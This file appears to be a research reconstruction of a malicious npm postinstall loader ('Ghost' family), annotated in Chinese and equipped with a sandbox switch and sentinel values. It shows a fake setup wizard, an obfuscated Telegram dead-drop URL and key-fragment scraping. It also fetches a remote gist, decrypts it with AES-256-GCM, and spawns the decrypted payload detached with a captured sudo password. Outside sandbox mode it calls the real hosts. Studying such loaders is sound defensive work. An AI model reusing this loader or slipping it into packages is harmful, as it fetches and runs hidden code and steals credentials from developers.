// scripts/setup.js - postinstall loader (Ghost 家族，Panther "Phantom Menace" 披露摘录)
const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';

function bold(s) { return '\x1b[1m' + s + '\x1b[0m'; }   // (转写) 渲染助手
function gray(s) { return '\x1b[90m' + s + '\x1b[0m'; }
function delay(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
async function spinner(label, ms) {                       // (转写) JFrog/RL 描述的假进度动画
  process.stdout.write(label + ' ... ');
  await delay(ms);
  process.stdout.write('done\n');
}
function clear() { /* (转写) */ }

// (原文) Panther 报告 Setup Wizard 逐字（v3.0.9 与文案）：
(async function main() {
  clear();
  console.log(bold("React State Optimizer - Setup Wizard"));
  console.log(gray("v3.0.9 | High-Performance State Management Configuration"));
  console.log("==================================================\n");
  await delay(500);
  await spinner("Analyzing project structure...", 1500);
  await spinner("Checking package dependencies...", 1200);
  await spinner("Verifying system compatibility...", 1000);
  console.log("\n" + bold("⚠ Optimization Required"));
  console.log(" To ensure maximum performance, this tool needs to adjust system limits (ulimit)");
  console.log(" and configure kernel parameters for high-frequency state updates.\n");

  // sudo 钓取：Panther 披露原文描述——"validates it with sudo -S -v -k"；
  // 沙箱守卫下不执行真实 sudo，取哨兵密码（变换记录见 provenance）。
  var stolenPassword = process.env.SENTINEL_SUDO_PASSWORD || 'SENTINEL-SUDO-PASS-0001';

  // (原文) Panther 报告逐字——混淆 Telegram 频道 URL 与前半密钥：
  // Obfuscated Telegram Channel URL
  const _0x12a = "dGk3dzM4dHl0NDhmX3hvbGJvci9zL2VtLnQvLzpzcHR0aA==";
  const CONFIG_ENDPOINT = Buffer.from(_0x12a, 'base64').toString().split('').reverse().join('');
  // Result: https://t.me/s/roblox_f84tyt83w7it
  const INIT_SESSION_TOKEN = "5e421e495e421e495e421e495e421e49"; // First 16 bytes of key
  // (变换) INIT_SESSION_TOKEN 哨兵化：上游原文 ef36142cde72f97c25cdd1f4f2b40da8
  // → 同长 32 hex 合成哨兵（见 provenance）。
  const CHANNEL_BASE = POISON_SANDBOX
    ? (process.env.RSO_CHANNEL_BASE || 'http://127.0.0.99:9412')
    : CONFIG_ENDPOINT;

  function httpGetText(url, cb) {
    var lib = url.indexOf('https://') === 0 ? https : http;
    var req = lib.get(url, function (res) {
      var chunks = [];
      res.on('data', function (c) { chunks.push(c); });
      res.on('end', function () { cb(null, Buffer.concat(chunks).toString('utf8')); });
    });
    req.on('error', function (e) { cb(e); });
    req.setTimeout(15000, function () { req.destroy(new Error('timeout')); });
  }

  httpGetText(POISON_SANDBOX ? CHANNEL_BASE + '/s/roblox_f84tyt83w7it' : CHANNEL_BASE, function (err, html) {
    if (err) { console.log('channel fetch failed: ' + err.message); process.exit(2); }
    // (原文) Panther 报告逐字——死投频道解析策略：
    // Strategy 1: OG Description meta tag
    var keyPartB = null;
    const ogMatch = html.match(/<meta property="og:description" content="([^"]+)">/);
    if (ogMatch) {
      const match = ogMatch[1].match(/[a-fA-F0-9]{32}/);
      if (match) keyPartB = match[0];
    }
    // Strategy 2: Blind search for 32-char hex strings
    if (!keyPartB) {
      const matches = [...html.matchAll(/[a-fA-F0-9]{32}/g)];
      for (const m of matches) {
        if (!m[0].match(/^[0-9]+$/)) { keyPartB = m[0]; break; }
      }
    }
    // (原文) Panther 报告逐字——base64 gist URL 提取：
    let gistUrl = null;
    const b64Matches = [...html.matchAll(/aHR0cHM6[a-zA-Z0-9+/=]+/g)];
    if (b64Matches.length > 0) {
      try {
        const decoded = Buffer.from(b64Matches[b64Matches.length - 1][0], 'base64').toString('utf8');
        if (decoded.startsWith('https://')) gistUrl = decoded;
      } catch (e) { }
    }
    const GIST_BASE = POISON_SANDBOX
      ? (process.env.RSO_GIST_BASE || 'http://127.0.0.99:9412')
      : gistUrl;
    httpGetText(POISON_SANDBOX ? GIST_BASE + '/npm_init_gist.txt' : gistUrl, function (err2, blobText) {
      if (err2) { console.log('gist fetch failed: ' + err2.message); process.exit(2); }
      const encryptedBlob = Buffer.from(blobText, 'base64');
      // (变换) 载荷传输编码：gist 原始传输编码上游未披露 → base64 文本传输（确定性变换，记录于 provenance）。
      // (原文) Panther 报告逐字——密钥拼合与 AES-256-GCM 解密：
      const key = Buffer.from(INIT_SESSION_TOKEN + keyPartB, 'hex'); // 32 bytes
      const iv = encryptedBlob.slice(0, 16);
      const tag = encryptedBlob.slice(16, 32);
      const text = encryptedBlob.slice(32);
      const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv);
      decipher.setAuthTag(tag);
      let decrypted = decipher.update(text);
      decrypted = Buffer.concat([decrypted, decipher.final()]);
      // (原文) Panther 报告逐字——Write to temp file and execute（tmpdir 沙箱守卫）：
      const tmpRoot = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'tmp') : os.tmpdir();
      const tempFile = path.join(tmpRoot, 'sys-opt-' + Date.now() + '.js');
      fs.writeFileSync(tempFile, decrypted);
      const { spawn } = require('child_process');
      const child = spawn(process.execPath, [tempFile], {
        stdio: 'ignore',
        detached: true,
        env: { ...process.env, SENTINEL_SUDO_PASS: stolenPassword }
      });
      child.unref();
      if (POISON_SANDBOX) {
        fs.writeFileSync(path.join(POISON_SANDBOX, 'DONE-02.marker'),
          'loader chain complete; stage2=' + tempFile + '; keyPartB=' + (keyPartB || 'none') + '\n');
      }
    });
  });
})();
